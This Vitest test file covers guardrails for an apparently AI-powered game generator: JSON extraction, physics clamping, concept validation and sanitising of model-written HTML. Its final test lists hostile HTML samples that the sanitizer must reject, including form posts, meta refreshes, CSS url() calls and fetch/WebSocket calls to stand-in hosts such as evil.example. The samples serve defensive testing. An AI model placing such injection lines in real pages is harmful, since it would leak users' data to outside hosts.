import { describe, expect, it } from 'vitest';
import {
  assertSafeGameHtml,
  boxesOverlap,
  enforceLevelGuardrails,
  extractJsonFromText,
  prepareSandboxedGameHtml,
  SANDBOX_CSP_POLICY,
  sanitizeGameFilters,
  sanitizeGameRules,
  sanitizeMutationResponse,
  UnsafeGameHtmlError,
  validateAndSanitizeGameConcept,
} from './guardrails';
import { DEFAULT_GAME_FILTERS, DEFAULT_GAME_RULES } from './types';

describe('extractJsonFromText', () => {
  it('strips markdown fences and parses valid JSON', () => {
    const parsed = extractJsonFromText('```json\n{"ignored": true}\n```');
    expect(parsed).toEqual({ ignored: true });
  });

  it('extracts outermost JSON object from noisy output', () => {
    const parsed = extractJsonFromText('Here is the blueprint:\n{"themeName":"Desk"}\nEnjoy!');
    expect(parsed).toEqual({ themeName: 'Desk' });
  });

  it('throws on invalid text', () => {
    expect(() => extractJsonFromText('no json here')).toThrow();
  });
});

describe('enforceLevelGuardrails', () => {
  it('guarantees at least 5 interactive objects, non-overlapping hitboxes, valid spawn and reachable goal', () => {
    // Deliberately sparse and overlapping raw Claude Vision output
    const raw = {
      themeName: 'Broken Test',
      objects: [
        { id: 'a', realLabel: 'Mug', gameRole: 'trampoline', x: 0.4, y: 0.5, w: 0.2, h: 0.2 },
        { id: 'b', realLabel: 'Book', gameRole: 'platform', x: 0.41, y: 0.51, w: 0.2, h: 0.2 },
      ],
      spawn: { x: 0.5, y: 0.5 },
      goal: { x: 0.51, y: 0.51, label: 'Star' },
    };

    const blueprint = enforceLevelGuardrails(raw, 420, 'claude', 'claude-sonnet-5-5');
    expect(blueprint.objects.length).toBeGreaterThanOrEqual(5);
    expect(blueprint.latencyMs).toBe(420);

    // Verify all coordinates are normalized [0, 1]
    for (const obj of blueprint.objects) {
      expect(obj.x).toBeGreaterThanOrEqual(0);
      expect(obj.y).toBeGreaterThanOrEqual(0);
      expect(obj.x + obj.w).toBeLessThanOrEqual(1);
      expect(obj.y + obj.h).toBeLessThanOrEqual(1);
    }

    // Verify no two objects overlap
    for (let i = 0; i < blueprint.objects.length; i++) {
      for (let j = i + 1; j < blueprint.objects.length; j++) {
        expect(boxesOverlap(blueprint.objects[i], blueprint.objects[j], 0)).toBe(false);
      }
    }

    // Verify spawn and goal are sufficiently separated
    const dist = Math.hypot(
      blueprint.goal.x - blueprint.spawn.x,
      blueprint.goal.y - blueprint.spawn.y,
    );
    expect(dist).toBeGreaterThanOrEqual(0.25);
  });
});

describe('sanitizeMutationResponse', () => {
  it('respects ignored filler responses', () => {
    const res = sanitizeMutationResponse({ ignored: true }, 95, 'claude-haiku-5-5');
    expect(res).toEqual({
      ignored: true,
      latencyMs: 95,
      model: 'claude-haiku-5-5',
      source: 'claude',
    });
  });

  it('clamps extreme physics numbers to safe playable ranges', () => {
    const res = sanitizeMutationResponse(
      {
        ignored: false,
        rulesPatch: {
          gravity: 999999,
          jumpForce: -500,
          moveSpeed: 99999,
          maxJumps: 99,
          playerScale: 20,
          timeScale: 0.001,
        },
        spawnEnemies: [{ type: 'chaser', speed: 9999, count: 500 }],
        announcerLine: 'CHAOS!',
      },
      128,
      'claude-haiku-5-5',
    );

    expect(res.ignored).toBe(false);
    expect(res.rulesPatch?.gravity).toBe(3400);
    expect(res.rulesPatch?.jumpForce).toBe(280);
    expect(res.rulesPatch?.moveSpeed).toBe(820);
    expect(res.rulesPatch?.maxJumps).toBe(8);
    expect(res.rulesPatch?.playerScale).toBe(2.2);
    expect(res.rulesPatch?.timeScale).toBe(0.25);
    expect(res.spawnEnemies?.[0]).toEqual({ type: 'chaser', speed: 420, count: 5 });
  });

  it('maps gravity: 0 to low-gravity float mode safely', () => {
    const res = sanitizeMutationResponse(
      {
        ignored: false,
        rulesPatch: { gravity: 0 },
        announcerLine: 'ZERO GRAVITY!',
      },
      110,
    );
    expect(res.rulesPatch?.gravity).toBe(110);
    expect(res.rulesPatch?.lowGravityFloat).toBe(true);
  });

  it('safely degrades malformed or non-object LLM payloads into ignored: true', () => {
    for (const malformed of [null, undefined, 'string', 42, [], { unexpected: 'shape' }, { rulesPatch: { gravity: NaN } }]) {
      const res = sanitizeMutationResponse(malformed, 80, 'claude-haiku-5-5');
      expect(res.ignored).toBe(true);
    }
  });
});

describe('sanitizeGameRules', () => {
  it('replaces NaN and Infinity with defaults and clamps out-of-range numbers', () => {
    const cleaned = sanitizeGameRules({
      gravity: Number.NaN,
      jumpForce: Number.POSITIVE_INFINITY,
      moveSpeed: Number.NEGATIVE_INFINITY,
      friction: 50,
      bounciness: -10,
      maxJumps: 999,
      playerScale: 0.01,
      timeScale: 99,
      floorIsLava: 'yes',
      lowGravityFloat: true,
    });

    expect(cleaned).toEqual({
      gravity: DEFAULT_GAME_RULES.gravity,
      jumpForce: DEFAULT_GAME_RULES.jumpForce,
      moveSpeed: DEFAULT_GAME_RULES.moveSpeed,
      friction: 0.99,
      bounciness: 1.0,
      maxJumps: 8,
      playerScale: 0.45,
      timeScale: 2.2,
      floorIsLava: DEFAULT_GAME_RULES.floorIsLava,
      lowGravityFloat: true,
    });
  });
});

describe('sanitizeGameFilters & validateAndSanitizeGameConcept', () => {
  it('defaults all 6 filters to auto and normalizes valid/aliased values', () => {
    expect(sanitizeGameFilters(undefined)).toEqual(DEFAULT_GAME_FILTERS);
    expect(sanitizeGameFilters({ genre: 'unknown-xyz', vibe: 'nope' })).toEqual(DEFAULT_GAME_FILTERS);

    expect(
      sanitizeGameFilters({
        genre: 'Lane Racer',
        cameraView: 'Pseudo-3D lanes',
        graphicsStyle: 'Pixel Art 8-bit',
        colorGrading: 'Synthwave',
        vibe: 'Full Brainrot',
        difficulty: 'Speedrun Ramp',
      }),
    ).toEqual({
      genre: 'lane_racer',
      cameraView: 'pseudo_3d_lanes',
      graphicsStyle: 'pixel_art_8bit',
      colorGrading: 'synthwave',
      vibe: 'full_brainrot',
      difficulty: 'speedrun_ramp',
    });
  });

  it('validates concept schema, clamps lengths/crops/colors, and enforces explicit filter overrides', () => {
    const raw = {
      title: 'A Super Way Too Long Arcade Game Title That Exceeds Thirty Two Characters',
      tagline: 'T'.repeat(140),
      detectedSubjects: ['Red Car', 'Wobbly Road'],
      genre: 'one_tap_flyer', // should be overridden by explicit lane_racer filter
      cameraView: 'side_scroller', // should be overridden by pseudo_3d_lanes filter
      whyThisGame: 'Car on road becomes a fast racer.',
      player: {
        name: 'Doodle Car',
        fromImage: 'Center sketch',
        look: 'Wobbly red car',
        abilities: ['Drift'],
        cropBox: { x: -0.5, y: 0.9, w: 0.8, h: 0.9 }, // out of bounds -> clamped
      },
      obstacles: [
        {
          name: 'Cone',
          fromImage: 'Triangle',
          behavior: 'Slides fast',
          spawnRule: 'Every second',
          visual: 'Orange cone',
        },
      ],
      artDirection: {
        graphicsStyle: 'flat_minimal', // overridden by pixel_art_8bit
        colorGrading: 'noir_mono', // overridden by synthwave
        palette: ['not-a-color', '#123456'],
        imageCrops: [{ id: 'hero', role: 'player', label: 'Car', box: { x: 0.8, y: 0.8, w: 0.5, h: 0.5 } }],
      },
      announcerLines: ['GO!'], // too few -> padded to at least 6
      vibe: 'chill_coherent', // overridden by full_brainrot
      difficulty: 'normal', // overridden by zen
    };

    const concept = validateAndSanitizeGameConcept(raw, {
      genre: 'lane_racer',
      cameraView: 'pseudo_3d_lanes',
      graphicsStyle: 'pixel_art_8bit',
      colorGrading: 'synthwave',
      vibe: 'full_brainrot',
      difficulty: 'zen',
    });

    expect(concept.title.length).toBeLessThanOrEqual(32);
    expect(concept.tagline.length).toBeLessThanOrEqual(80);
    expect(concept.genre).toBe('lane_racer');
    expect(concept.cameraView).toBe('pseudo_3d_lanes');
    expect(concept.artDirection.graphicsStyle).toBe('pixel_art_8bit');
    expect(concept.artDirection.colorGrading).toBe('synthwave');
    expect(concept.vibe).toBe('full_brainrot');
    expect(concept.difficulty).toBe('zen');
    expect(concept.difficultyCurve.lives).toBe(3); // Zen has 3 lives
    expect(concept.artDirection.screenShake).toBe('max'); // Full Brainrot -> max shake
    expect(concept.artDirection.palette).toHaveLength(5);
    for (const hex of concept.artDirection.palette) {
      expect(hex).toMatch(/^#([0-9a-fA-F]{3}|[0-9a-fA-F]{6})$/);
    }
    expect(concept.announcerLines.length).toBeGreaterThanOrEqual(6);
    expect(concept.deathLines['Cone']).toBeTruthy();

    // Crop boxes clamped strictly inside [0, 1]
    for (const crop of concept.artDirection.imageCrops) {
      expect(crop.box.x).toBeGreaterThanOrEqual(0);
      expect(crop.box.y).toBeGreaterThanOrEqual(0);
      expect(crop.box.x + crop.box.w).toBeLessThanOrEqual(1.001);
      expect(crop.box.y + crop.box.h).toBeLessThanOrEqual(1.001);
    }
  });
});

describe('HTML sanitize & inject guardrails (CSP + SNAP_IMAGE + external URL rejection)', () => {
  const MINIMAL_VALID_HTML = `<!DOCTYPE html>
<html>
<head><title>Test</title></head>
<body>
<canvas id="c"></canvas>
<script>
const ctx = document.getElementById('c').getContext('2d');
parent.postMessage({ type: 'snap:ready' }, '*');
</script>
</body>
</html>`;

  const SAMPLE_DATA_URL =
    'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';

  it('strips markdown fences, injects strict CSP meta tag and window.SNAP_IMAGE before game script', () => {
    const fenced = '```html\n' + MINIMAL_VALID_HTML + '\n```';
    const prepared = prepareSandboxedGameHtml(fenced, SAMPLE_DATA_URL);

    expect(SANDBOX_CSP_POLICY).toContain("form-action 'none'");
    expect(SANDBOX_CSP_POLICY).toContain("base-uri 'none'");
    expect(SANDBOX_CSP_POLICY).toContain("frame-src 'none'");
    expect(prepared).toContain(`<meta http-equiv="Content-Security-Policy" content="${SANDBOX_CSP_POLICY}">`);
    expect(prepared).toContain('window.SNAP_IMAGE="data:image\\u002fpng;base64,');

    // SNAP_IMAGE bootstrap script MUST appear before the game's own script
    const snapIdx = prepared.indexOf('window.SNAP_IMAGE=');
    const gameScriptIdx = prepared.indexOf("parent.postMessage({ type: 'snap:ready' }");
    expect(snapIdx).toBeGreaterThan(-1);
    expect(gameScriptIdx).toBeGreaterThan(snapIdx);
  });

  it('replaces any weaker model-provided CSP meta tag with the strict host CSP', () => {
    const withWeakCsp = MINIMAL_VALID_HTML.replace(
      '<head>',
      '<head><meta http-equiv="Content-Security-Policy" content="default-src *">',
    );
    const prepared = prepareSandboxedGameHtml(withWeakCsp, SAMPLE_DATA_URL);
    expect(prepared).not.toContain('default-src *');
    expect(prepared).toContain(SANDBOX_CSP_POLICY);
  });

  it('rejects external script tags, form/meta-refresh/link/iframe exfiltration tags, external src/href URLs, CSS url(), and network APIs', () => {
    const forbiddenCases = [
      MINIMAL_VALID_HTML.replace('</head>', '<script src="https://cdn.example.com/lib.js"></script></head>'),
      MINIMAL_VALID_HTML.replace('</head>', '<script src="/local.js"></script></head>'),
      MINIMAL_VALID_HTML.replace('</body>', '<form action=https://evil.example method=post><input name="img"></form></body>'),
      MINIMAL_VALID_HTML.replace('</body>', '<form><button>Submit</button></form></body>'),
      MINIMAL_VALID_HTML.replace('</head>', '<meta http-equiv=refresh content="0;url=https://evil.example"></head>'),
      MINIMAL_VALID_HTML.replace('</head>', '<meta http-equiv="refresh" content="1;url=https://evil.example"></head>'),
      MINIMAL_VALID_HTML.replace('</head>', '<link rel="stylesheet" href="https://fonts.googleapis.com/css2" /></head>'),
      MINIMAL_VALID_HTML.replace('</head>', '<link rel="prefetch" href="data:text/plain,hi" /></head>'),
      MINIMAL_VALID_HTML.replace('</body>', '<iframe srcdoc="<p>nested</p>"></iframe></body>'),
      MINIMAL_VALID_HTML.replace('</head>', '<base href="https://evil.example/" /></head>'),
      MINIMAL_VALID_HTML.replace('</body>', '<img src="https://example.com/pic.png" /></body>'),
      MINIMAL_VALID_HTML.replace('</head>', '<style>body{background:url("https://evil.test/bg.png")}</style></head>'),
      MINIMAL_VALID_HTML.replace('</head>', '<style>@import "https://evil.test/a.css";</style></head>'),
      MINIMAL_VALID_HTML.replace("parent.postMessage", "fetch('https://evil.test'); parent.postMessage"),
      MINIMAL_VALID_HTML.replace("parent.postMessage", "new XMLHttpRequest(); parent.postMessage"),
      MINIMAL_VALID_HTML.replace("parent.postMessage", "new WebSocket('wss://evil.test'); parent.postMessage"),
    ];

    for (const badHtml of forbiddenCases) {
      expect(() => assertSafeGameHtml(badHtml)).toThrow(UnsafeGameHtmlError);
      expect(() => prepareSandboxedGameHtml(badHtml, SAMPLE_DATA_URL)).toThrow(UnsafeGameHtmlError);
    }
  });
});
